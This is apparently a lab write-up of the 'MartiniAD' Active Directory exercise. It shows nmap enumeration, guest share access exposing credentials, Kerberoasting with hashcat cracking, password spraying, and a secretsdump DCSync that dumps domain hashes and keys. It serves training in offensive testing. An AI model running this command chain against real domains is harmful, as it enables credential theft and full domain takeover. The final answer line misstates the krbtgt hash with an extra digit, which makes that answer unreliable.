---
title: 'MartiniAD'
date: '2026-12-06'
excerpt: 'Easy - Windows (Active Directory)'
prog: 'Hack Smarter Labs - December 2026'
type: 'labs'
---

<div class="writeup-header">
<div class="writeup-header-text">
<div class="writeup-org">Hack Smarter</div>
<h1 class="writeup-title">MartiniAD</h1>
<div class="writeup-date">December 2026 &middot; Labs</div>
</div>
</div>
<p class="lead mb-4"><b>Objective</b><br />
An adult beverage company "Martini Bars" recently had a corporate breach and the compliance and risk team dictates they perform a penetration test at one of their branch offices. The Hack Smarter team has been authorized to perform an internal black box pentest.
<br /><br />
<b>Initial Access</b><br />
The client has provided you with VPN access to their internal network, but no credentials.
<br /><br />
<b>Open Ports</b>

```
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
3389/tcp  open  ms-wbt-server
5985/tcp  open  wsman
9389/tcp  open  adws
```
</p>


<h4 class="mb-3">Tasks</h4>
<p class="mb-2"><strong>Question 1:</strong> What is is the KRBTGT NT Hash?</p>
<p class="mb-3">We begin with a Nmap scan.</p>

```console
user@debian:~/martiniad$ nmap -sC -sV -A 10.0.22.197 -Pn
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-06 11:47 +08
Nmap scan report for 10.0.22.197 (10.0.22.197)
Host is up (0.26s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-06 03:47:51Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS0., Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
3389/tcp open  ms-wbt-server
| ssl-cert: Subject: commonName=DC01.DRY.MARTINI.BARS
| Not valid before: 2026-12-05T03:38:53
|_Not valid after:  2027-06-06T03:38:53
| rdp-ntlm-info: 
|   Target_Name: DRY
|   NetBIOS_Domain_Name: DRY
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: DRY.MARTINI.BARS
|   DNS_Computer_Name: DC01.DRY.MARTINI.BARS
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-06T03:48:07+00:00
|_ssl-date: TLS randomness does not represent time
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.95%I=7%D=12/6%Time=6B14DAEC%P=x86_64-pc-linux-gnu%r(Te
SF:rminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0\x02\
SF:0\0\0");
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-06T03:48:08
|_  start_date: N/A
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required
|_clock-skew: mean: -1s, deviation: 0s, median: -1s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 80.71 seconds
```

<p class="mb-3">Then we check for anonymous share access.</p>

```console
user@debian:~/martiniad$ nxc smb 10.0.22.197 -u '' -p '' --shares
SMB         10.0.22.197     445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.22.197     445    DC01             [+] DRY.MARTINI.BARS\: 
SMB         10.0.22.197     445    DC01             [*] Enumerated shares
SMB         10.0.22.197     445    DC01             Share           Permissions     Type       Remark
SMB         10.0.22.197     445    DC01             -----           -----------     ----       ------
SMB         10.0.22.197     445    DC01             ADMIN$                          DISKTREE   Remote Admin
SMB         10.0.22.197     445    DC01             C$                              DISKTREE   Default share
SMB         10.0.22.197     445    DC01             IPC$                            IPC        Remote IPC
SMB         10.0.22.197     445    DC01             NETLOGON                        DISKTREE   Logon server share 
SMB         10.0.22.197     445    DC01             notes                           DISKTREE   
SMB         10.0.22.197     445    DC01             SYSVOL                          DISKTREE   Logon server share 
```

<p class="mb-3">Since the anonymous share approach did not work, we attempt guest authentication.</p>

```console
user@debian:~/martiniad$ nxc smb 10.0.22.197 -u 'Guest' -p '' --shares
SMB         10.0.22.197     445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.22.197     445    DC01             [+] DRY.MARTINI.BARS\Guest: 
SMB         10.0.22.197     445    DC01             [*] Enumerated shares
SMB         10.0.22.197     445    DC01             Share           Permissions     Type       Remark
SMB         10.0.22.197     445    DC01             -----           -----------     ----       ------
SMB         10.0.22.197     445    DC01             ADMIN$                          DISKTREE   Remote Admin
SMB         10.0.22.197     445    DC01             C$                              DISKTREE   Default share
SMB         10.0.22.197     445    DC01             IPC$            READ            IPC        Remote IPC
SMB         10.0.22.197     445    DC01             NETLOGON                        DISKTREE   Logon server share 
SMB         10.0.22.197     445    DC01             notes           READ,WRITE      DISKTREE   
SMB         10.0.22.197     445    DC01             SYSVOL                          DISKTREE   Logon server share 
```

<p class="mb-3">Notice there is a <code>notes</code> share. Let's connect to it.</p>

```console
user@debian:~/martiniad$ smbclient \\\\10.0.22.197\\notes -N
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sun Jan 18 00:38:39 2026
  ..                                DHS        0  Sun Jan 18 00:38:33 2026
  notes.txt                           A      129  Sun Jan 18 00:38:47 2026

		7731967 blocks of size 4096. 1637001 blocks available
smb: \> get notes.txt
getting file \notes.txt of size 129 as notes.txt (0.1 KiloBytes/sec) (average 0.1 KiloBytes/sec)
smb: \> exit
user@debian:~/martiniad$ cat notes.txt
- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
mprice:*martini*
```

<p class="mb-3">We have obtained the credentials. Now we need to confirm if they are valid.</p>

```console
user@debian:~/martiniad$ nxc ldap 10.0.22.197 -u 'mprice' -p '*martini*'
LDAP        10.0.22.197     389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert) 
LDAP        10.0.22.197     389    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
```

<p class="mb-3">Next, we will attempt kerberoasting with the obtained credentials.</p>

```console
user@debian:~/martiniad$ GetUserSPNs.py 'DRY.MARTINI.BARS'/'mprice':'*martini*' -dc-ip 10.0.22.197 -outputfile kerberoastables.txt
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName         Name        MemberOf                                                         PasswordLastSet             LastLogon  Delegation 
---------------------------  ----------  ---------------------------------------------------------------  --------------------------  ---------  ----------
HTTP/athena.dry.martini.bar  ATHENA_SVC  CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS  2026-01-21 02:20:32.856622  <never>               



[-] CCache file is not found. Skipping...
```

<p class="mb-3">We found that a user has SPN set, this means we can try and brute force the hash.</p>

```console
user@debian:~/martiniad$ hashcat -m 13100 kerberoastables.txt /usr/share/wordlists/rockyou.txt
hashcat (v6.2.6) starting

...
[truncated]
...

$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS/ATHENA_SVC*$5454b9852b1310ef78e57a86fee470f0$765852831c792ce9641db12bf87f7a201d9b9815968edd6a304f8418ee56df23bed3ceef400614c3d3b2444d242602a00ce1409a38cd9f79d15f86a61379a1f657f298db0e559bc70e443640f7c2d1b96506781cba0ce3ad46afea7847f4090552ed1f4606f49bb6cbb5a36c933d27ee82c7167a8fa672fbc8f45e92d241352f0ce550d3c400da200138cd0d369fc08a667f6caed51d0b9505df749acb2c4966c927ea684d345aba87e9298bcbbdf545ac0ad005285e8cf234168a6fb0aec3fe26d337d42244a99ddcc9eff3b94db3fe971360a12ab690a006061a55f4334ca0c1618e73b7fd9402ccb4b80acee892d1d7eaca26b8a31d99f15fa449a0b19cb02f134dafd7aeb387855860a76d46ee9df13582c4307e26772fe4639ff7ee1067c165fa6dd48b7096e2f6383299d108e83127eaf9e542ef8b06ac83d85f9b562ef412442cff3782bd75476d6e618a642ac259d56215cb2d0ef1e08f3cb338d229c27982d160599eb13d02d45bb04b45a8f94134b520ab826e2e07a13eb610e6d2c09019eb815061c9134614bf8d953e89b012867683dd690bb6d80f4793d3291541760385ee8cbd466fd5d5635301f919dcf7574d56a232665665dc5da9e639bc4ea1831d0ad0e367976e78305e0975b237f6008583192818da37b55ee72fe5fa4cbf3ae969356645cc705de98859001c2d50c36d594a60d63456d57f01c5eebf6e8efd92593ccee3f3dc8d90f42ad1f7a35728a380b0dfb60d01bc3ef9a95381d7428390816832754427b2984f50996b5aceacce848cafb6b07a18695242d0da5fb7a4e330d0ebd6610f4ae745ecaa0e7ca901bdc9d360810d6e590a52267e1cadec6fe7a384de0e3cba63f05b498e4369a6744d69002c50436d579e84373b0d0f8f85353de90fa7753a4b29d52f12d9ae577cf415b5d83338577596e31205b015400d245a6f52b8f74788b4225648bb40029596813cc48a113e9d895f9f6b4c24afd132ffe59646f7ead4a180a2573a37bd46aa95561f631148c0317015e07c45c094435a28f52a0a895b11b824f835d4ec2f7f44a0b31e12e56b8b44db40571f1a73edda2bdb50a82f09b461d705bf35d3bd33db1ef7424c60a1881d246abb6512a09547c47eca49da0fbb8077118b5e40183f6a8da3e08ced79ad4538c8244ec015817c3a39af5e957722806af2f82cc82bae5789acd5d1378c335f12b548f2a356f5fbca1ec36986c401a4519928831d8eae20cb697eb7bc054e9fdb93b030d0eaa340e096cb27a16eb5d94bddbc75daf8c326ae730992f0e1891f3f350e6781e1931266c7ba28f8aa73519e06a0f95de93294f141f0e7a5b683c3d36cae8c69ba48ed61d2751d9d4776b1f33e414c87e6ce8ce858ef90c2747fb862de00005f0b0b1e95475499493d8ba4167728091a7945a007863fe50b89c78a9451ea462e53a74f1737e75db04e5150f8357cd43f8116f73334261ee73ac0cc6472de9116e57371e262d720d21e4dd3cde1:1dirtymartini
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTIN...d3cde1
Time.Started.....: Sun Dec  6 12:40:02 2026 (13 secs)
Time.Estimated...: Sun Dec  6 12:40:15 2026 (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:  1036.7 kH/s (0.37ms) @ Accel:256 Loops:1 Thr:1 Vec:16
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 13021696/14344384 (90.78%)
Rejected.........: 0/13021696 (0.00%)
Restore.Point....: 13021184/14344384 (90.78%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#1....: 1dog0cat -> 1dezkidz
Hardware.Mon.#1..: Util: 91%

Started: Sun Dec  6 12:39:38 2026
Stopped: Sun Dec  6 12:40:16 2026
```

<p class="mb-3">We need to confirm if the credential obtained is valid.</p>

```console
user@debian:~/martiniad$ nxc ldap 10.0.22.197 -u 'ATHENA_SVC' -p '1dirtymartini'
LDAP        10.0.22.197     389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert) 
LDAP        10.0.22.197     389    DC01             [+] DRY.MARTINI.BARS\ATHENA_SVC:1dirtymartini 
```

<p class="mb-3">To perform privesc on <code>athena.t0</code>, we need to spray password against the domain users with the found password.</p>

```console
ser@debian:~/martiniad$ nxc ldap 10.0.22.197 -u 'mprice' -p '*martini*' --users-export users.txt
LDAP        10.0.22.197     389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert) 
LDAP        10.0.22.197     389    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
LDAP        10.0.22.197     389    DC01             [*] Enumerated 6 domain users: DRY.MARTINI.BARS
LDAP        10.0.22.197     389    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                               
LDAP        10.0.22.197     389    DC01             Administrator                 2026-01-13 00:00:19 2        Built-in account for administering the computer/domain      
LDAP        10.0.22.197     389    DC01             Guest                         <never>             0        Built-in account for guest access to the computer/domain    
LDAP        10.0.22.197     389    DC01             krbtgt                        2026-01-17 09:19:20 0        Key Distribution Center Service Account                     
LDAP        10.0.22.197     389    DC01             mprice                        2026-01-18 00:40:55 0                                                                    
LDAP        10.0.22.197     389    DC01             athena.t0                     2026-01-21 02:20:44 0                                                                    
LDAP        10.0.22.197     389    DC01             ATHENA_SVC                    2026-01-21 02:20:32 0                                                                    
LDAP        10.0.22.197     389    DC01             [*] Writing 6 local users to users.txt
user@debian:~/martiniad$ nxc ldap 10.0.22.197 -u users.txt -p '1dirtymartini'
LDAP        10.0.22.197     389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert) 
LDAP        10.0.22.197     389    DC01             [-] DRY.MARTINI.BARS\Administrator:1dirtymartini 
LDAP        10.0.22.197     389    DC01             [-] DRY.MARTINI.BARS\Guest:1dirtymartini 
LDAP        10.0.22.197     389    DC01             [-] DRY.MARTINI.BARS\krbtgt:1dirtymartini 
LDAP        10.0.22.197     389    DC01             [-] DRY.MARTINI.BARS\mprice:1dirtymartini 
LDAP        10.0.22.197     389    DC01             [+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)
```

<p class="mb-3">Now we attempt full domain compromise via DC Sync attack. With the access to <code>athena.t0</code>, we have the permissions to dump all users and computers from the domain.</p>

```console
user@debian:~/martiniad$ secretsdump.py 'DRY.MARTINI.BARS'/'athena.t0':'1dirtymartini'@10.0.22.197
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xb2f01e3e3c1aa452de55002fbe88214a
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:920ae267e048417fcfe00f49ecbd4b33:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
DRY\DC01$:aes256-cts-hmac-sha1-96:b9f6b5d8d6d1f34401795aad2c448b17eb0e51453e090bdbc198be0ac04bf9b1
DRY\DC01$:aes128-cts-hmac-sha1-96:da65b915b71c714b2ba300d21997797d
DRY\DC01$:des-cbc-md5:67c12507e6ea944a
DRY\DC01$:plain_password_hex:540041006b0039004b007500370035005000540061004c007500420034005300720034007a0042006c007100750076004200390049004400780046006100420078007900570036002b00750045006e003d007a006900360033004f0041006700370073005000780049006b00530061002b002b003d003d0031005000720057007300350037003100510045002b00480031004800340079002b00440035005900640044007600640048004f0072004e0067003500410050004c004a006200650066006400620054004e0054006800410035003100730063005a0062005600650067003d0053003100340056006700670075007500780068005600690056003d006500630047005600530069006f00510058003d006e007300300071006100520058004e007800470070006200570034004900720043006600320078005900490054006a005300320030006c0075006200520069004d00440067007300440072007300310061006d007100390033005400670047006200790068006400710054007a0062006c0075003d0077005600440049004b00380066002b004a0058004f0077006800770047006300640037006f006c0076004e00320030006900380051004f00430061004f004f006c006b004a0044006f0056004d005a00790045006e004c00440042006400330065004b0057005800580066006f004f00590069006900
DRY\DC01$:aad3b435b51404eeaad3b435b51404ee:d5c9a4eadf0f4d0db49d94e2254f8c63:::
[*] DPAPI_SYSTEM 
dpapi_machinekey:0xf2a16bffe9821b781c11e6abc7c86537a314dcbb
dpapi_userkey:0xf6f64677bd9484d59e36c9a2b933b81d16c3f5c9
[*] NL$KM 
 0000   D6 F9 1E BE 20 95 21 6A  88 22 1F 5C 92 CE 2C 8A   .... .!j.".\..,.
 0010   BB CF 2C 38 59 53 A4 3A  EF A0 03 DA EA A5 A8 CF   ..,8YS.:........
 0020   0E 6F 91 92 02 3E 5B 45  40 E2 C7 A8 D5 DA 8B 11   .o...>[E@.......
 0030   6D 77 6B 5F 3F 78 48 12  0F BF A8 CE 06 C2 C6 7C   mwk_?xH........|
NL$KM:d6f91ebe2095216a88221f5c92ce2c8abbcf2c385953a43aefa003daeaa5a8cf0e6f9192023e5b4540e2c7a8d5da8b116d776b5f3f7848120fbfa8ce06c2c67c
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:d5cad8a9782b2879bf316f56936f1e36:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22ebc290e67668629c8d0812662a9c51:::
DRY.MARTINI.BARS\mprice:1104:aad3b435b51404eeaad3b435b51404ee:821e97e217ddc6e433ac92e0b92955fc:::
DRY.MARTINI.BARS\athena.t0:1105:aad3b435b51404eeaad3b435b51404ee:5f4ae3ddff03f730dd0f1ab97f5849eb:::
DRY.MARTINI.BARS\ATHENA_SVC:1106:aad3b435b51404eeaad3b435b51404ee:5f4ae3ddff03f730dd0f1ab97f5849eb:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:d5c9a4eadf0f4d0db49d94e2254f8c63:::
[*] Kerberos keys grabbed
Administrator:0x14:99a71052cd68e924eec9cf8a584d87e078ffad22fb2e33afc922404b0f4d87d7
Administrator:0x13:36ebe3323c3bf7178d5d89ebc0e3f1b3
Administrator:aes256-cts-hmac-sha1-96:ab535f3a35d406cd9a2ab55e4b5ac037b1bcf6ff7c0fe70cc5e3fd05eb7e85e9
Administrator:aes128-cts-hmac-sha1-96:46a8a37a5f4c1da2f17e36965dd6561d
Administrator:0x17:d5cad8a9782b2879bf316f56936f1e36
krbtgt:aes256-cts-hmac-sha1-96:b2679af0c2283eff6926eda9fcdac99c7bc2b118158df3934a33d5f4f50baed3
krbtgt:aes128-cts-hmac-sha1-96:bfb79c68ae71254e572fd65dd34f5b5c
krbtgt:0x17:22ebc290e67668629c8d0812662a9c51
DRY.MARTINI.BARS\mprice:0x14:3b3563e3bdc4cce3220d51867bbcb8d830a840ae78432e0722b545da9f401164
DRY.MARTINI.BARS\mprice:0x13:a2e065848dc2faecefa27d335cd5ebfc
DRY.MARTINI.BARS\mprice:aes256-cts-hmac-sha1-96:092d7fc4f6b1222436778e6bb6eccd5b82d4e2b5312c276f7a6c53afe5061846
DRY.MARTINI.BARS\mprice:aes128-cts-hmac-sha1-96:0063cbe70b3626bb09b5b26dfabe040f
DRY.MARTINI.BARS\mprice:0x17:821e97e217ddc6e433ac92e0b92955fc
DRY.MARTINI.BARS\athena.t0:0x14:54eb9e1180c0285453533d176b3be7617d1fedb9f06091e73e2e5fd9b8215160
DRY.MARTINI.BARS\athena.t0:0x13:0137cc7731a76b1d1dc50564410e7cf6
DRY.MARTINI.BARS\athena.t0:aes256-cts-hmac-sha1-96:8d4ed2234bb59fc1ca26dc088be3898b4049b2908a4f72c9e531036a9756c979
DRY.MARTINI.BARS\athena.t0:aes128-cts-hmac-sha1-96:746057ac92411bf547e6ea27c7a4a99a
DRY.MARTINI.BARS\athena.t0:0x17:5f4ae3ddff03f730dd0f1ab97f5849eb
DRY.MARTINI.BARS\ATHENA_SVC:0x14:0ce1d6094d25abd2b9894883bdfced0da53e93a33c6013ce0fb7214873754419
DRY.MARTINI.BARS\ATHENA_SVC:0x13:24298886655586580fa8dc97a7dbd1f6
DRY.MARTINI.BARS\ATHENA_SVC:aes256-cts-hmac-sha1-96:726be946b26085fe0e21c3603b7a4648d14f5dafa0859f0e0bfca047b828e8fa
DRY.MARTINI.BARS\ATHENA_SVC:aes128-cts-hmac-sha1-96:d58ac3c4825b34faff4ece06402d9f6d
DRY.MARTINI.BARS\ATHENA_SVC:0x17:5f4ae3ddff03f730dd0f1ab97f5849eb
DC01$:0x14:9be2f2388e8127a4f070139a86bcddfcbafa7ede78f72310d215fb91ea9bcb16
DC01$:0x13:3ca0d5670216054884921b66ee3b7cfe
DC01$:aes256-cts-hmac-sha1-96:b9f6b5d8d6d1f34401795aad2c448b17eb0e51453e090bdbc198be0ac04bf9b1
DC01$:aes128-cts-hmac-sha1-96:da65b915b71c714b2ba300d21997797d
DC01$:0x17:d5c9a4eadf0f4d0db49d94e2254f8c63
[*] Cleaning up... 
[*] Stopping service RemoteRegistry
[-] SCMR SessionError: code: 0x41b - ERROR_DEPENDENT_SERVICES_RUNNING - A stop control has been sent to a service that other running services are dependent on.
[*] Cleaning up... 
[*] Stopping service RemoteRegistry
Exception ignored in: <function Registry.__del__ at 0x7f627b762160>
Traceback (most recent call last):
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/winregistry.py", line 172, in __del__
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/winregistry.py", line 169, in close
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/examples/secretsdump.py", line 410, in close
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/smbconnection.py", line 633, in closeFile
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/smb3.py", line 1364, in close
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/smb3.py", line 474, in sendSMB
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/smb3.py", line 443, in signSMB
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/crypto.py", line 150, in AES_CMAC
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/Cryptodome/Cipher/AES.py", line 229, in new
KeyError: 'Cryptodome.Cipher.AES'
Exception ignored in: <function Registry.__del__ at 0x7f627b762160>
Traceback (most recent call last):
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/winregistry.py", line 172, in __del__
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/winregistry.py", line 169, in close
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/examples/secretsdump.py", line 410, in close
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/smbconnection.py", line 633, in closeFile
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/smb3.py", line 1364, in close
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/smb3.py", line 474, in sendSMB
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/smb3.py", line 443, in signSMB
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/impacket/crypto.py", line 150, in AES_CMAC
  File "/home/user/.local/share/pipx/venvs/impacket/lib/python3.13/site-packages/Cryptodome/Cipher/AES.py", line 229, in new
KeyError: 'Cryptodome.Cipher.AES'
```

<p class="mb-5"><strong>Answer:</strong> 222ebc290e67668629c8d0812662a9c51</p>
<br />




<hr />
<section class="text-center" style="margin-top:1.5rem; margin-bottom:1.5rem;">
<p class="mb-1" style="font-style:italic; font-size:1.125rem;">See you in the next Hacking Lab.</p>
<p class="mb-0" style="font-weight:700;">@aaronamran</p>
<p class="text-muted small mt-1">December 2026</p>
</section>

<div class="writeup-nav">
</div>
</div>